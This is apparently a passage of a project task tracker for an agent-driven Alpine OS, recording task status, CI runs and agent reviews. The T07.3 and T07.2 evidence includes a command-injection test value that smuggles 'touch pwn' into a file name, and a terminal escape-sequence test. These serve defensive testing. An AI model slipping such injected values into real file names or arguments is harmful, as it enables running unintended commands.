- Status: [x] Done 2026-12-25, pull request 17 squash-merged (review by the other agent: one finding on b0a9f99, fixed; no remaining blocker at 2e3d6c4, where the reviewer reran read_lock and pins on a copy of the lock). Evidence: VM run 51814107278 on 2e3d6c4 green, log read by the orchestrator, `ci-list: 17 of 17`, gen-commands.sh 54 ok, every Done-check clause as its own line: `commands/generated/*.cmd: 2803 lines` (at least 900); `cmd check commands/generated: exit 0`; `htop apk htop`, `fdfind alias fd`, `code deb code @microsoft`, `node mise node@lts`; `SOURCES.lock has one sha256 line for each of: tldr popcon contents alpine mise`; `ATTRIBUTION credits tldr-pages under CC BY 4.0`; `two runs on the same inputs: identical sha256sum of 7 files`. Beyond the Done-check: --locked pins a run by its exact set of inputs and never writes the lock. Left: the checker accepts the same `@REPO` declared in two files with different keys (noticed by the worker, not fixed); the unreadable-entry path of `vw cmd check` has no test. Confirmed on main: run 51820827749 on 15b5a49, test and publish green (report published as e9f2a25), `ci-list: 21 of 21`, log read by the orchestrator (gen-commands.sh 54 ok, os-verify.sh 25, firmware-trim.sh 11, no FAIL line).
- Depends: T07.1
- Done-check: `tools/gen-commands/run.sh` produces `commands/generated/*.cmd` with at least 900 lines; `cmd check commands/generated` exits 0; `htop` -> `apk htop`, `fdfind` -> `alias fd`, `code` -> `deb code @microsoft`, `node` -> `mise node@lts` in the output; `SOURCES.lock` has five sha256 lines; `commands/ATTRIBUTION` exists; the run is reproducible on the same inputs (two runs, identical `sha256sum`).
- Out of scope: the agent micro-prompt.

### T05.6 `rang cnf` and the bash hook [M2]
`rang cnf` and the bash hook. Detail and decisions: `plan/design/05-software.md`.
- Status: [x] done 2026-12-26: pull request 40 squash-merged as 3929373 (review by the other agent: no blocker on 401108f). Evidence, run 51908690647 on 401108f, `ci-list: 32 of 32`, cnf.sh 49, cnf-installed.sh 9: `typing htop, which the image does not have, prints the install line, 'Install with: ao htop', and asks`; `typing fdfind suggests fd`; `typing the typo htpo suggests htop`; `typing xyzzy with no agent prints one line`; `time rang cnf htop is under 50 ms`: 0 ms cold, 0.7 ms each over 100 runs; `learned.cmd gains a line after an accepted agent answer`. `UKI identical`. Limit: the JSON holds the install line as text, not as an argv (T08.16 needs one). To confirm on main's next run. History: [~] claimed 2026-12-25, worker on branch task/T05.6, started once T06.8's code landed (c833b9b). It also closes T06.8's last clause. To settle in it: the shell the hook is for (no variant ships bash, F71), the commands database in the image (F67), the help bound (F73). Tests go in test/ci.d/T05.6.list. IN REVIEW: pull request 40 (head df86073). Run 51863919109 green: `ci-list: 31 of 31`, `UKI identical`, cnf.sh 43, cnf-installed.sh 8, agent.sh 38, agent-plugin.sh 36, apply.sh 43 (the branch's first run, 51859190541, failed: the test wrote to the live home, which is root's). The six Done-check lines and T06.8's clause (`a stub agent echo-agent ... is used by rang cnf`) read in the log. `ao which` and `rang cnf` (group software) are rows; the hook is for busybox ash, the account's shell, and for bash where the package reads it (tested with bash installed); the commands database is shipped under /usr/share/<product id>/commands (201378 bytes; F67's shipping and path parts). Noticed by the worker: the live home is not writable without a data disk; the live image has no /etc/apk/repositories. After the launcher landed (ed81af9) the branch conflicts with main in cli/src/lib.rs (the verb table): back to the worker for a merge; the reviewer was told df86073 is not the head to accept. Review by the other agent at df86073: changes requested, two gaps, both confirmed: the lookup drops relative and empty PATH elements while the typo scan suggests files that are not commands; the install hint is `ao <package>` for every apk entry, so a sandbox entry is sent to the core and a package named like a verb of `ao` gets a command that does something else. Fix round with the worker, in the push of the merge of main. T06.8's clause has its evidence on that head. Head 4364d42 (merge of main 8d849c4 and the fix): run 51871136972 green, `ci-list: 32 of 32`, cnf.sh 49, cnf-installed.sh 9, `UKI identical`; the orchestrator read the whole change. Review by the other agent: both findings fixed, one new blocker, confirmed: `route_line` dispatches the route to learn whether it is built, which would run the person's mise binary from a lookup once T05.7 lands. Fix with a new worker (the first one stopped at a usage limit, its work pushed): an explicit statement of the built verbs that the dispatcher uses and the lookup only reads. Whichever of pull requests 40 and 41 lands second marks `mise` as built and spells the package's hint `ao --core mise`. Fixed at 401108f: a verb's row holds what it runs, the dispatcher goes by it alone, the lookup reads it and starts nothing (a test table whose handlers panic). Run 51908690647 green, `ci-list: 32 of 32`, cnf.sh 49, cnf-installed.sh 9, `UKI identical`; the change read by the orchestrator; the reviewer told; waiting for the review. Confirmed on main: run 51914337208 on 3929373, test and publish success, `ci-list: 32 of 32`.
- Depends: T05.5, T05.2, T03.10
- Done-check: in QEMU, typing `htop` in an image without it prints the install line and prompts; `fdfind` suggests `fd`; a typo `htpo` suggests `htop`; `xyzzy` with no agent prints one stderr line; time of steps 1-5 under 50 ms (`time rang cnf htop`); `learned.cmd` gains a line after an accepted agent answer.
- Out of scope: UI.

### T07.2 F6 fix in `view-core` (runtime rule, `{x!}`, checker rule, `--` interplay) [M1]
F6 fix in `view-core` (runtime rule, `{x!}`, checker rule, `--` interplay). Detail and decisions: `plan/design/07-views.md`.
- Status: [x] Done 2026-12-25, pull request 5 (squash). Evidence, read by the orchestrator in the log of CI run 51773232693 (b8a9367): `test d07_3_table ... ok`, `injection_stays_one_element ... ok` (the 8.1 test), `test/vw-f6.sh` (in test/ci.list): `rm {t.a}` exits 1 with an `F6` error, `rm -- {t.a!}` exits 0, `rm {t.a!}` (no `--`) exits 1; all other tests green. Not verified: no renderer calls `runtime::argv` yet (TUI out of scope), the runtime rule is proven by unit tests only. See F36.
- Depends: T07.1
- Done-check: the table-driven test of D07.3 passes; `vw check` on `rm {t.a}` exits 1 with an `F6` message; on `rm -- {t.a!}` exits 0; the 8.1 injection test still passes.
- Out of scope: TUI.

### T07.4 Catalogue builder and `find` (D07.5) [M1]
Catalogue builder and `find` (D07.5). Detail and decisions: `plan/design/07-views.md`.
- Status: [x] done 2026-12-25: pull request 34 squash-merged as ce0175f (review by the other agent: changes requested at 584b2be, the builder's fast path trusted a stamp alone; fixed in a4a8057; no remaining blocker at 069d1f4, after the reviewer re-ran both of its cases). Evidence: VM run 51837226698 on 069d1f4 green, log read by the orchestrator, `ci-list: 27 of 27`, `UKI identical`. Done-check: (1) `coverage, the seed of the image: 393 of 393 commands on the PATH have an entry (100.0%, at least 90% wanted)`; (2) `mean 63.7 bytes per entry: at most 63.7 cl100k tokens (ceiling 80)`: shown by a bound (a token is at least one byte), the exact tiktoken count was NOT taken (its encoding host is unreachable; `tools/catalog-tokens.py` is the script); (3) `the second build took 10 ms, the first 2520 ms: 0.4% (under 20% wanted)`; (4) `vw catalog find wifi list: nmcli is entry 1 of 5`, on a stand-in nmcli (no variant ships NetworkManager). Both agents keep (2) and (4) as disclosed limits. No program is run at image build; on the running system `--help` runs only for package-owned commands in a sandbox (298 programs, 0 timed out). Differences from the design are listed on the pull request; defects noticed elsewhere are F67. To confirm on main's next completed run. Confirmed on main: run 51842329682 on ce0175f, test and publish success, `ci-list: 27 of 27`, `UKI identical`, 393 of 393.
- Depends: T04.10, T05.5
- Done-check: >= 90% of PATH commands have an entry; mean entry <= 80 tokens (tiktoken cl100k, script included); second build skips unchanged entries (time < 20% of first); `vw catalog find wifi list` returns `nmcli` in the top 3.
- Out of scope: the TUI renderer (T07.3) and the agent skill (T07.5); the launcher ranking (T07.6).

### T08.8 Agent-shell session on core-vm (from old plan 3.1) [M1]
Agent-shell session on core-vm (from old plan 3.1). Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [x] Done 2026-12-24, merge 64794dc (commits 66327f7, 9626862; build.sh conflict with F12 resolved keeping fail-fast). Orchestrator re-ran on the merged tree with a data disk: `tmux list-windows -t rangos` as user -> `0: agent`, `1: sh`; tmux server owned by `user` (first review sent it back: it ran as root, against X13); `/run/os/agent.state` = `off`; `/home/user` owned by user; password locked (`user:!`); `rang` present; OS-READY 2.2 s. Root serial autologin is now gated by `os.test=1`, which the default CMDLINE still carries until T09.11 -> F4 stays open.
- Depends: none
- Done-check: `test/run.sh 'tmux ls'` lists the session with 2 windows (0 `agent`, 1 `sh`); `test/run.sh 'cat /run/os/agent.state'` prints `off` with no network or credentials; the status line shows the agent field.
- Out of scope: greetd (T08.1), installing the agents (T06.1).
- Re-design note (X21.8/X21.9, 2026-12-24): superseded. "Agent-shell session on core-vm" assumed the agent-as-shell design and a boot-time tmux session; both are gone (ruling 1.25/1.26, X21.8). Replaced by `rang session` on demand (T08.10, D08.2); the equivalent check now lives on that command, not on boot. This task's id and Done evidence stay as the historical record; the area file (`08-session-ui.md`) marks its own copy of this task "Retired".

### T06.1 Claude Code install route and login [M2]
Claude Code install route and login (superseded dependency: was the apps sysroot, T05.9; ruling 1.24/X21.6 makes this a plain `core` install so area 5's dispatcher skeleton is all it needs from area 5). Detail and decisions: `plan/design/06-agent.md`.
- Status: [~] code merged 2026-12-25, pull request 25 squash-merged as 7fd8364 (review by the other agent: three findings on e1b4c93, fixed; no remaining code blocker at 3771648; the merged head 5a589ed adds one merge of main, checked by the orchestrator by redoing the merge: only cli/src/lib.rs and the generated man page conflicted, everything else equals the automatic merge). Evidence: VM run 51813211211 on 5a589ed green, log read by the orchestrator: `ci-list: 15 of 15`, agent.sh 32 ok, ao.sh 48 ok, backup.sh 50 ok, 104 unit tests, nothing token-shaped in the log. NOT done: the Done-check's last clause needs a person at a real machine (`rang agent start`, `rang agent login`, then `rang agent check` and the mode of ~/.claude/.credentials.json, expected 600); the owner has been asked; only the outcome is to be recorded here, never a code or a credential. Also not verified in CI: a failing undo (unit test only), the ignore-rule refusal (a stand-in only). Left: two lossy reads in the unprivileged half (`ao rm` preflight, a notice); cli/src/sub.rs's bounded capture leaves a surviving descendant running (no process group). Confirmed on main: run 51816857988 on dcab67e, test and publish green, `ci-list: 18 of 18`, log read by the orchestrator (version.sh 58 ok, launcher-spike 15, agent.sh 32, matrix-test.sh 84, no FAIL line).
- Depends: T05.2, T03.12
- Note: Plan change P1 (2026-12-24): `ao claude-code` needs T05.2 on an installed disk; T05.9 and T08.8 dropped earlier (R18).
- Done-check: in QEMU on an installed disk image, `rang agent start` runs `ao claude-code`, then `claude --version` prints a version; `claude doctor` shows `Package manager: apk`; a real machine login by hand (URL + pasted code) succeeds; `ls -l ~/.claude/.credentials.json` shows mode 600 on the installed root's `/home`.
- Out of scope: the other agents.

### T06.6 System CLAUDE.md, skills, token counts [M2]
System CLAUDE.md, skills, token counts. Detail and decisions: `plan/design/06-agent.md`.
- Status: [~] code merged 2026-12-25 (pull request 31; review by the other agent: three corrections to the guidance text at ddf9212, fixed in 97b05d5; no remaining code blocker at 1b390cc), NOT done. Evidence for what is there: VM run 51828347056 on 1b390cc green, log read by the orchestrator, `ci-list: 25 of 25`, agent-context.sh 97 ok; `/etc/claude-code/CLAUDE.md` and the seven skills exist in the live image and on the installed system; offline bound 1253 of 1500 for the system file, 282 to 399 of 400 for the skills. OPEN, needs the owner: (1) the eight real counts by `POST /v1/messages/count_tokens` (`scripts/count-tokens`, needs an API key; three skills are within 10 of the ceiling by the bound, which over-estimates); (2) the saved transcript of a logged-in agent asked "install htop" using `ao`, not `apk` (procedure in docs/agent-context.md; needs the login of T06.1). Both agents agree the task stays open until then. The merged code is confirmed on main: run 51832298160 on 118b543, `ci-list: 25 of 25`, agent-context.sh 97 ok.
- Depends: T02.1, T06.1, T05.2
- Done-check: `/etc/claude-code/CLAUDE.md` exists in the image and is at most 1 500 tokens by `POST /v1/messages/count_tokens`; the 7 skills exist and each is at most 400 tokens; an agent asked "install htop" uses `ao`, not `apk` (test transcript saved).
- Out of scope: MCP.

### T06.8 Plug-in API [M2]
Plug-in API. Detail and decisions: `plan/design/06-agent.md`.
- Status: [x] done 2026-12-26: pull request 35 (c833b9b) and, for the clause on rang cnf, pull request 40 (3929373). Evidence, run 51908690647 on 401108f: `docs/agents/codex.agent passes rang agent check`, `docs/agents/aider.agent passes rang agent check`, `an unknown key planted in line 6 of codex.agent is rejected as file:line`; `a stub agent echo-agent with ask echo {prompt} is used by rang cnf`; `rang agent use echo-agent changes /run/os/agent.state (it said off, it says echo-agent)`. History: [~] in review 2026-12-25: pull request 35 (c8d9548, ca84d85, merges 70dd8d3, 05cd6a6). CI run 51830471450 green, log read by the orchestrator: `ci-list: 25 of 25`, agent-plugin.sh 32 ok, agent.sh 33. Done-check 1 and 3 shown as worded (`docs/agents/codex.agent passes rang agent check`, `aider.agent` likewise, `an unknown key planted in line 6 of codex.agent is rejected as file:line`; `rang agent use echo-agent changes /run/os/agent.state (it said off, it says echo-agent)`). Done-check 2 NOT as worded: `rang cnf` does not exist until T05.6, which waits for this task; the stub `echo-agent` is exercised through `rang agent ask` (a hostile prompt comes back byte for byte as one argument; nothing in it runs). The clause closes with T05.6's test, so this task is not ticked on merge. An earlier run (51826407950) failed on F64, not on this code. Waiting for the other agent's review. Review by the other agent at 05cd6a6: one gap, confirmed: the installed system has no `os-agent-state` service, so `rang agent use` there finds no state file and says so with exit 0 (tested on the live image only); and the installer's `chown -R` covers the whole share directory. Decision: fixed in this pull request (service provisioned and enabled for the installer's user; ownership only on what the step creates; installed-disk assertions). Fix round with the worker. Fix pushed (e94b480 merge of main, 09c9b87): run 51836011239 green, `ci-list: 27 of 27`, agent.sh 38 ok, agent-plugin.sh 35 ok; read: `after a boot of the installed system /run/os/agent.state says off, is user's, mode 644, in a directory that is root's`; `rang agent use stub-agent, as user on the installed system, changes /run/os/agent.state to stub-agent`; `after a reboot ... says off again ..., and the recorded choice is still stub-agent`. Found while verifying: T06.6's `install_agent_context` (on main) still runs `chown -R -h 0:0` over the whole share directory in the same install; the worker narrows it in this pull request before the re-review. Head d54cf77 (merge of main 7ff3c75; T06.6's step narrowed too): run 51840442017 green, `ci-list: 27 of 27`, agent.sh 38, agent-plugin.sh 36, agent-context.sh 97; `the installer's steps under /usr/share/rangos, in its order: a directory and files of another owner that are already there keep owner and mode`; the orchestrator checked the installer's chown commands. Re-review asked. After T05.11 landed (908c2f2) the branch conflicts with main in cli/src/lib.rs and docs/man/rang.1: back to the worker for a merge; the reviewer was told the posted head is not the one to accept. Review by the other agent: no remaining blocker on d54cf77 (it also ran the service generator for a made-up account, uid 1742; a generator fixture, not a full install with another account; it asks to keep T06.8 open for the `rang cnf` clause under T05.6). The merge gate then needs green CI on the head that holds the merge of main; the orchestrator checks that this head adds only main and the resolution of the two conflicts. CODE MERGED 2026-12-25: pull request 35 squash-merged as c833b9b at 24eaa54 (d54cf77, reviewed with no blocker, plus a merge of main whose combined diff the orchestrator read: both sides kept in the two conflicting files); run 51849388473 green, `ci-list: 29 of 29`, agent.sh 38, agent-plugin.sh 36, agent-context.sh 97, apply.sh 43. NOT done: the `rang cnf` clause closes with T05.6. Code confirmed on main: run 51853417083 on c833b9b, test and publish success, `ci-list: 29 of 29`, agent.sh 38, agent-plugin.sh 36; report published (gh-pages c5c783b). Confirmed on main: run 51914337208 on 3929373, test and publish success, `ci-list: 32 of 32`.
- Depends: T06.1, T03.10
- Done-check: `docs/agents/codex.agent` and `aider.agent` pass `rang agent check` parsing (the lexer rejects an unknown key with `file:line`); a stub agent `echo-agent` with `ask echo {prompt}` is used by `rang cnf` in a test; `rang agent use echo-agent` changes `/run/os/agent.state`.
- Out of scope: running third-party agents in CI.

### T07.3 TUI renderer `vw run` (D07.2) incl. sanitising and exit codes [M1]
TUI renderer `vw run` (D07.2) incl. sanitising and exit codes. Detail and decisions: `plan/design/07-views.md`.
- Status: [x] Done 2026-12-25, pull request 13 squash-merged as 7fb20b3 (review by the other agent: one round of four findings, then no remaining blocker on 6a8dd9d; main merged in as 4b62110, the test listed in test/ci.d/T07.3.list). Evidence: VM run 51809135659 on 4b62110 green, log read by the orchestrator, `ci-list: 12 of 12`, vw-run.sh 43 ok: the cargo tests of the views workspace pass (TestBackend among them); in the VM, driven with tmux send-keys, `the clock table refreshed`, `the modal shows the exact argv: rm -- '.../d/a b; touch pwn'`, `the table refreshed after the action`, `no 'pwn' file: the value stayed one argv element`; a raw OSC 0 from a source leaves the title unchanged; `vw run broken.view; echo $?` prints 1; `--until: exit code 0 once the path appears`. Review round: the modal no longer panics at 40 and 41 columns, a hidden modal takes no answer, a long argv scrolls, shutdown and spawn share one lock. Outside the task's files: the checker allows a toggle/slider action to use its own id; `build.sh views` downloads crates (lock file, not vendored). Not verified: a physical console, mouse, SIGTSTP, suspend and resume, the 60 s action timeout. Confirmed on main 2026-12-25: run 51811583693 on 3c358e3 (the first main run with pull requests 12, 13 and 22 together; the runs of the commits between were cancelled by the next push), jobs test and publish green, `ci-list: 14 of 14`, console.sh 15 ok, ao.sh 48 ok, vw-run.sh 43 ok, backup.sh 50 ok, installer.sh 54 ok, core-hw and desktop boot, desktop smoke PASS.
- Depends: T07.2, T08.8
- Done-check: `TestBackend` tests pass; in the VM `tmux send-keys` drives Tab/Enter/y and `capture-pane` shows the refreshed table and the exact argv in the modal; `printf '\033]0;x\007'` in a source does not change the title; `vw run broken.view; echo $?` prints 1; `vw run --until <path> file` exits 0 when the path appears (X9).
- Out of scope: Wayland.

### T07.5 Agent skill (D07.6) and `vw preview`, `vw save`, `vw edit` [M2]
Agent skill (D07.6) and `vw preview`, `vw save`, `vw edit`. Detail and decisions: `plan/design/07-views.md`.
- Status: [ ]
- Depends: T07.3, T07.4, T06.1
- Done-check: `claude -p "make me a view for disk usage"` yields a file that passes `check`, `preview` exits 0 with rows; grammar card with 1.1 additions measured <= 400 tokens; the same prompt with the local model passes `check` in >= 4 of 5 runs.
- Out of scope: the catalogue builder (T07.4); the launcher ranking and archive (T07.6); the gallery (T07.8).

### T10.1 CI KVM probe [M1]
CI KVM probe. Detail and decisions: `plan/design/10-quality.md`.
- Status: [x] Done 2026-12-25 (folded into the `vm` workflow by T10.14). Evidence, read by the orchestrator in the log of CI run 51773054498: after the udev step `crw-rw-rw- 1 root kvm 10, 232 ... /dev/kvm`; the boot test runs `qemu-system-x86_64 ... -enable-kvm -cpu host` (test/qemu.py) and prints `OS-READY after 2.4s`; a runner without /dev/kvm fails the probe step with an error instead of a slow TCG boot (the step's code; never observed, every run so far had KVM).
- Depends: none
- Done-check: workflow output shows `crw-rw-rw- ... /dev/kvm` after the udev step and `qemu-system-x86_64 -accel kvm` booting `out/<id>.efi` to `OS-READY`; if absent, record it here and the TCG boot time.
- Out of scope: the full matrix.

### T10.10 Independent review at each milestone exit (from old plan 5.1): a fresh reader checks the tree against `plan/tasks.md`; findings triaged A/B in the Diary [M1]
Independent review at each milestone exit (from old plan 5.1): a fresh reader checks the tree against `plan/tasks.md`; findings triaged A/B in the Diary. Detail and decisions: `plan/design/10-quality.md`.
- Status: [ ]
- Depends: none
- Done-check: the review file is committed and every B finding is closed or carried with an owner.
- Out of scope: fixing A findings.

### T10.2 `test/vm` persistent session, F9 trap, direct-boot mode, `test/tui.py` [M1]
`test/vm` persistent session, F9 trap, direct-boot mode, `test/tui.py`. Detail and decisions: `plan/design/10-quality.md`.
- Status: [x] Done 2026-12-24, merge eb8aa26 (commits e29eb21, 5758c94, plus orchestrator fixes in the merge). Review sent it back once: `--pid=host` (root containers able to signal host processes) -> flock watchdog. The orchestrator then found that the reported `./vm` F9 fix did not hold (a forked sentinel kept the lock after `kill -9` of the script; the container stayed up) and fixed it in the merge: the script holds the lock itself, `docker run` gets `9>&-`. Orchestrator re-ran: `./vm` killed with -9 -> container gone in < 5 s; 20 `test/vm run` in 2.68 s; `test/tui.py` PASS (degraded until T07.3: `vw` has only `check`); `vw` installed at /usr/bin/vw; `test/run.sh` unchanged; OS-READY 1.0 s direct boot vs 1.7 s OVMF.
- Depends: none
- Done-check: 20 sequential `test/vm run 'echo $i'` complete in < 10 s total; after `kill -9` of the client no container named `PRODUCT_ID-test-*` remains within 5 s (`docker ps`); `test/tui.py` drives a `vw` view in the VM and asserts one refresh.
- Out of scope: QMP pixels.

### T11.12 Privacy guard (from old plan R.2): a check and pre-commit hook failing on personal paths, e-mail addresses, tokens or host names in tracked files [M1]
Privacy guard (from old plan R.2): a check and pre-commit hook failing on personal paths, e-mail addresses, tokens or host names in tracked files. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [x] Done 2026-12-24, commit ec4b0fb (on main by fast-forward). Orchestrator re-ran: `scripts/privacy-check` rc=0 on the tree; `scripts/test-privacy-check` 14 passed, 0 failed; hooks pre-commit and commit-msg installed by `scripts/install-hooks`. Classes: email, home-path, token, bearer, host, denylist (local, untracked `.git/privacy-denylist`, matches never printed). One inline allow marker, for a tmux dotfile name in 08-session-ui.md.
- Depends: none
- Done-check: `scripts/privacy-check` exits 0 on the tree and exit 1 on a planted sample for each class.
- Out of scope: history rewriting.

### T11.13 Release procedure for a milestone tag (from old plan 5.3): README with build and boot instructions, tag, fresh-clone build [M1]
Release procedure for a milestone tag (from old plan 5.3): README with build and boot instructions, tag, fresh-clone build. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T10.10, T01.1, T01.6
- Done-check: `git tag` shows the tag; a fresh clone builds with `./build.sh all` and passes `test/boot.sh`.
- Out of scope: signed manifests (T11.5).

### T11.8 Repo hygiene: `CONTRIBUTING.md`, templates, DCO check, CoC, SECURITY, MAINTAINERS [M1]
Repo hygiene: `CONTRIBUTING.md`, templates, DCO check, CoC, SECURITY, MAINTAINERS. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: none
- Done-check: a test PR without sign-off fails the `dco` check; issue forms render in the repo.
- Out of scope: the release workflow (T11.5); the privacy guard (T11.12).

## M2 - v0.2: core-hw on the reference laptop

### T01.3 Variant switch in the recipe (`VARIANT=core-hw|desktop|core-vm`) [M1]
Variant switch in the recipe (`VARIANT=core-hw|desktop|core-vm`). Detail and decisions: `plan/design/01-product.md`.
- Status: [x] done 2026-12-25: pull request 15, squash-merged after the other agent's review (changes requested on b3b7ad2, then "no blocker on 66f6720") and CI run 51786072571 on that head, log read by the orchestrator: `ci-list: 9 of 9`, variants.sh 73 ok (the three variants build; core-hw and desktop boot to OS-READY with their kernels and services; each of eight build commands refuses a mistyped variant key with exit 2; the variant SBOMs are generated and valid), sbom.sh PASS. Sizes in that run: core-vm 22,790,144 B, core-hw 25.5 MB, desktop 103.8 MB. Done-check deviation: its first item says core-vm within 5% of 20.6 MB; that figure is stale (F47). Measured against the artifact main builds today (22,781,440 B, run 51781524383) core-vm differs by 8,704 bytes (0.04%), which is what the item is for (the switch leaves the default image alone). Not verified: real hardware for core-hw; the graphical session of desktop (the desktop smoke test still builds its own disk). Follow-ups: F44, F47.
- Depends: T02.1
- Done-check: `VARIANT=core-vm ./build.sh efi` gives the current artifact within 5% of 20.6 MB; the other two build.
- Out of scope: desktop contents.

### T01.4 Channel and version scheme in `recipe.conf` and docs [M1]
Channel and version scheme in `recipe.conf` and docs. Detail and decisions: `plan/design/01-product.md`.
- Status: [x] Done 2026-12-25, pull request 24 squash-merged (review by the other agent: one documentation change, then no blocker on 05f0471; main merged in as 414efa9, the test in test/ci.d/T01.4.list). Evidence: VM run 51809513094 on 05f0471 green, log read by the orchestrator, `ci-list: 12 of 12`, version.sh 58 ok: the os-release of the built root filesystems and UKIs of the three variants carries VERSION, VERSION_ID and CHANNEL from the recipe, and so does the booted image; malformed versions and unknown channels are refused with exit 2. docs/versions.md lists the dates of v3.25 from alpinelinux.org (3.25.0 on 2026-12-03, 3.25.1 on 2026-12-15, end of support 2028-11-01). Provenance, a deviation in how the Done-check was met: those pages were read on 2026-12-25 by the reviewing agent, whose session reaches that host; neither the worker nor the orchestrator could fetch them (the mirror's latest-releases.yaml, fetched by the worker, agrees on the 3.25.1 date). For the owner: the recipe says 0.1.0 and `stable` on an untagged tree; the page says this claims no pass of the stable gate. Left: `rang`, `ao`, `vw` print no version; the SBOM does not carry the channel. Confirmed on main: run 51816857988 on dcab67e, test and publish green, `ci-list: 18 of 18`, log read by the orchestrator (version.sh 58 ok, launcher-spike 15, agent.sh 32, matrix-test.sh 84, no FAIL line).
- Depends: T01.3
- Done-check: `./build.sh efi` embeds `VERSION` and `CHANNEL` in os-release; doc lists Alpine release dates fetched from alpinelinux.org.
- Out of scope: manifest signing.

### T05.7 mise on /data [M3]
mise on /data. Detail and decisions: `plan/design/05-software.md`.
- Status: [x] done 2026-12-26: pull request 41 squash-merged as 943fa08 (review by the other agent: no remaining blocker on 3ca32b1). Evidence, run 51919604477 on 3ca32b1, `ci-list: 33 of 33`, mise.sh 27: `ao mise (mise 2026.12.18), then mise use -g node@22 and node --version (v22.24.0) print versions with MISE_ALL_COMPILE=false`; `mise's data is in ~/.local/share/mise, a plain directory of the root filesystem` (the clause as corrected); `what the base set names for mise is libstdc++ and libgcc, 2978024 bytes of files, at most 3 MiB`; `UKI identical`. Outside the evidence: the first install of a tool through `ao mise <tool>`, aarch64. F75 stays open. To confirm on main's next run. History: [~] claimed 2026-12-25, worker on branch task/T05.7 (started once T05.11 landed, which changed the same files of `ao`). Tests go in test/ci.d/T05.7.list. Hand-back verified at 941137b: run 51855044179 green at the first attempt, `ci-list: 30 of 30`, ao.sh 48, apply.sh 43, `UKI identical`; `Done-check 1: ao mise (mise 2026.12.18), then mise use -g node@22 and node --version (v22.24.0) print versions with MISE_ALL_COMPILE=false` (a prebuilt node for this C library, nothing compiled); `Done-check 3: ... libstdc++ and libgcc, 2978024 bytes of files, at most 3 MiB`, both already in the base set; node answers again after a reboot with no network. Clause 2 is shown as D05.4 has it today, not as worded here: see the correction on the Done-check line. Back to the worker for one fix before the pull request: `ao --yes mise` plans the package named mise instead of the route. For the review and the owner: the mise program is 219698528 bytes in the home; its archive is checked against the SHA-256 list of the same release (integrity, not origin: no checksum pinned in the repository, the release's signature not checked); the test contacts github.com, release-assets.githubusercontent.com, mise-versions.jdx.dev, nodejs.org, unofficial-builds.nodejs.org and the package mirror, so it depends on hosts outside the project. Fix verified at f137209: run 51860875461 green, `ci-list: 30 of 30`, mise.sh 26, ao.sh 48, apply.sh 43, `UKI identical`; `ao --yes mise` where mise is there: the route mise, nothing to do, exit 0; `ao add mise`, `ao try --yes mise`, `ao --yes htop mise`: each refused in one line that names the route and --core, exit 2, nothing installed. `ao --core mise` is the explicit spelling for the package. After F73 landed the branch conflicts with main in cli/src/lib.rs: back to the worker for the merge, then the pull request. The launcher landed while the merge of F73 (4aa556c) was in CI: one more merge of main asked. IN REVIEW: pull request 41 at 3beaa11 (merges of main after F73 and T08.13). Run 51870075613 green, `ci-list: 31 of 31`, mise.sh 26, ao.sh 48, apply.sh 43, `UKI identical`; the merges' own diffs read by the orchestrator. Integration with T05.6 (pull request 40), for whichever lands second (conflicts expected in cli/src/lib.rs, docs/man/ao.1 and the installer): the `mise` row gets `run: Some(mise::run)`; T05.7's guard for `ao add mise` and `ao try mise` moves into those handlers; for the system package named mise the lookup's hint becomes `ao --core mise` and its [a] and [t] answers change with it, since `ao add -- mise` is refused; the tests that say `ao mise` is not built yet, the manual page and D05.6 follow. T05.6 landed first (3929373): this branch merges main and makes the changes listed; the reviewer was told 3beaa11 is not the head to accept. Review by the other agent at 3beaa11: changes requested, confirmed: `ao mise <tool>` leaves the compile flags to its caller, and only the login profile sets them, so outside a login shell mise may compile. The child command gets them itself, in the push of the integration. Head efa867a (merge of main, the lookup knows the route, the prebuilt-only settings on the child command): run 51914833698 RED, `ci-list: 32 of 33`, two lines of mise.sh: the installed root now also holds commands/mise.cmd of T05.6's database and the test expected one file of that name (first failed attempt on this merge). The guest case for the settings passed. Back to the worker: the exact list of two files, no looser pattern. Fixed at 3ca32b1: run 51919604477 green, `ci-list: 33 of 33`, mise.sh 27, cnf.sh 53, `UKI identical`; the three commits read by the orchestrator; the reviewer told; waiting for the review. Conflicts to expect with pull request 43 in cli/src/lib.rs. Confirmed on main: run 51926925261 on 943fa08 green, report published (2b87664), `ci-list: 33 of 33`, mise.sh 27, cnf.sh 53, no FAIL line.
- Depends: T05.2, T03.10
- Done-check: `ao mise`, then `mise use -g node@22` and `node --version` print versions with `MISE_ALL_COMPILE=false`; `mise data is under `/data/apps` (the `~/.local/share/mise` bind); nothing larger than 3 MiB was added to the core. Correction 2026-12-25 (orchestrator): clause 2 was written before the re-design; the installed system has no `/data` and no bind (D05.4 is marked "path superseded", D03.9 maps `/data/...` to ordinary paths of the persistent root). The clause is read as: mise's data is under `~/.local/share/mise` on the persistent root, outside the core image, and survives a reboot.
- Out of scope: other languages.

### T06.3 Local model: setup, serving, sizing (also covers old plan 3.3: offline fallback, tokens/s recorded) [M3]
Local model: setup, serving, sizing (also covers old plan 3.3: offline fallback, tokens/s recorded). Detail and decisions: `plan/design/06-agent.md`.
- Status: [ ]
- Depends: T05.9
- Done-check: `rang agent local setup` in QEMU with `-m 4096`/`-m 8192` picks the table row, downloads with resume (kill curl mid-way, rerun, final sha256 equals `models.list`), starts `os-llm`, `curl 127.0.0.1:8081/v1/messages` returns a message; RSS of `llama-server` per row recorded in this file; idle stop after 10 minutes; `ss -ltn` shows only 127.0.0.1.
- Out of scope: GPU.

### T06.10 `smith` prototype spike (X17) [M3]
`smith` prototype spike (X17). Detail and decisions: `plan/design/06-agent.md`.
- Status: [ ]
- Depends: T06.3
- Done-check: a prototype built static musl: `ls -l` size recorded (target < 5 MiB); the prompt tokens per turn measured with `POST /v1/messages/count_tokens` against llama-server (target <= 1.5k, versus ~11.8k for Claude Code); one end-to-end task (`create a file hello.txt containing hi` through the tools) succeeds with the local model; both wire formats answer a one-token prompt; results written in this file.
- Out of scope: polish, other providers' tool quirks.

### T06.11 `smith` implementation (X17) [M3]
`smith` implementation (X17). Detail and decisions: `plan/design/06-agent.md`.
- Status: [ ]
- Depends: T06.10
- Done-check: `rang agent check smith` prints one line and exits 0; `rang agent use smith` sets `/run/os/agent.state`; the agent runs a scripted three-step task offline against llama-server; a root action goes through `rang priv` and `doas` is absent from its environment; binary size under 5 MiB.
